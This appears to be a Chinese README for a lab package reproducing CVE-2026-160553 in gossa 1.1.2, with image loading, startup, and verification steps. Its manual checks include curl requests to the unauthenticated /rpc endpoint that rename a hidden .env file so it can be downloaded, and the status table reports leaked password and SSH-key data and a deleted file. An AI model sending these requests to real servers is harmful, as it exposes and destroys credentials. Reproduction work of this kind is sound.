# gossa 1.1.2 漏洞复现环境（CVE-2026-160553）

本目录是 gossa 1.1.2 的漏洞复现交付包：一条 CVE 的 PoC、PCAP 证据、报告与镜像清单。
详见 `REPORT-CVE-2026-160553.md`；本 README 只做镜像使用说明与索引导航。

## 镜像与外部 tar

- 镜像 tag：`gossa:1.1.2-w035`
- 镜像 digest：`sha256:a416680fb031e2f3e405b7a705afebb7d3a3ef2569f086225eb423da728c1201`（role=repro）
- 外部 tar：位于交付目录之外的 `docker_tar/` 目录（本项目为 `/home/wsl/chat/docker_tar/`，`*.tar` 自发现），
  校验和以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准（不要依赖 `.tar.sha256` 伴生文件）。
- 导入与校验：

  ```bash
  cd /home/wsl/chat/docker_tar
  ls -l *.tar && sha256sum *.tar     # 与 MANIFEST.json 的 tar_sha256/tar_bytes 核对
  docker load -i *.tar
  docker images | grep gossa          # 得到 gossa:1.1.2-w035
  ```

- 镜像由上游 pldubouilh/gossa tag `v1.1.2` 源码构建（多阶段：golang alpine 构建 → alpine 运行），
  数据目录 `/data` 预置：`.env`、`.ssh/id_rsa`、`.delete-me`、`.delete-twin`（隐藏）与 `visible.txt`（可见）。
- 瘦身审计（`MANIFEST.json` 的 `image.slimming`，profile=`repro-rebuild`）：before 1,004,584,804 bytes
  → after 17,403,946 bytes；methods：multi-stage-build、alpine-slim-runtime-base、
  drop-golang-toolchain-and-source、ldflags-strip-symbols、non-root-user。

## 启动与访问

```bash
docker run -d --name gossa-w035 -p 127.0.0.1:18112:8001 gossa:1.1.2-w035
docker port gossa-w035                 # 8001/tcp -> 127.0.0.1:18112
curl --noproxy '*' http://127.0.0.1:18112/   # 应看到目录列表（含 visible.txt）
```

- 入口命令：`/gossa -h 0.0.0.0 -p 8001 /data`（容器内监听 8001；默认即 `-k=true`、可写、无认证）。
- 如需用 `run-app.sh` 或 `docker run -P`：每次都会重新分配随机宿主端口，务必用 `docker port <容器名>` 现查；
  `-P` 会把端口发布到宿主所有接口，推荐像上面一样显式绑定 `127.0.0.1`。
- 默认凭据：**无**（gossa 自身不带认证，登录/HTTPS 由前置反向代理负责）。

## 一键验证

```bash
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-160553.py \
    --target http://127.0.0.1:18112 --cve CVE-2026-160553 \
    --project . --capture-port 18112 --update-manifest
# 期望末行：REPRO_VERIFY: PASS
```

手工复核：
- `curl --noproxy '*' http://127.0.0.1:18112/visible.txt` → 200 `GOSSA-VISIBLE-BASELINE-FILE`
- `curl --noproxy '*' http://127.0.0.1:18112/.env` → 500 `error`（对照：隐藏文件被拒）
- `curl --noproxy '*' -X POST -d '{"call":"mv","args":["/.env","x.txt"]}' http://127.0.0.1:18112/rpc` → 500 `error`（带前导斜杠被拒）
- `curl --noproxy '*' -X POST -d '{"call":"mv","args":[".env","x.txt"]}' http://127.0.0.1:18112/rpc` → 200 `ok`，
  再 `curl --noproxy '*' http://127.0.0.1:18112/x.txt` → 200，返回 `.env` 内容

注意：PoC 会改变容器内数据（重命名/删除隐藏文件），重跑验证前请重建容器。

## 已知现象

- 隐藏文件在目录列表中不显示（`-k=true` 默认行为），这是正常现象。
- 构造非法路径的请求会被 gossa 处理为 HTTP 500 `error`（`exitPath` recover 后的固定响应），不是服务故障。
- 无认证是 gossa 的设计（由外围代理做认证），不要误以为是镜像配置缺失。

## 安全声明

- 镜像为**漏洞复现用途**，示例数据是伪造的隐藏文件（非真实密钥）。
- gossa 无内建认证，默认口令弱/无；**严禁暴露到公网或不可信网络**，只绑 `127.0.0.1` 或隔离网络使用。

## 范围与边界

- 只在 gossa v1.1.2 默认参数下复现；未覆盖 `-ro=true`、非默认 `-prefix`、其他版本与 `/zip`、`/post` 路径。
- 完整边界、对照表与证据见 `REPORT-CVE-2026-160553.md`。

## 文档索引

- `REPORT-CVE-2026-160553.md` —— 复现报告（结论 PASS）
- `poc/cve-2026-160553.py` —— PoC
- `evidence/CVE-2026-160553.pcap` —— 抓包证据（sha256 见 `evidence/SHA256SUMS`、`evidence/MAP.tsv`）
- `docs/CVE-2026-160553-nvd-candidates.md` —— NVD/CVE.org 扩展检索结果（已选 0 条）
- `MANIFEST.json` —— 交付契约

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160553 | PASS | 155 | evidence/CVE-2026-160553.pcap | poc/cve-2026-160553.py | REPORT-CVE-2026-160553.md | unauthenticated POST /rpc with leading slash blocked (.env: HTTP 500); without leading slash renamed hidden .env -> visible leak file (HTTP 200), downloaded DB_PASSWORD and .ssh/id_rsa private key marker; rpc rm deleted hidden .delete-me |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
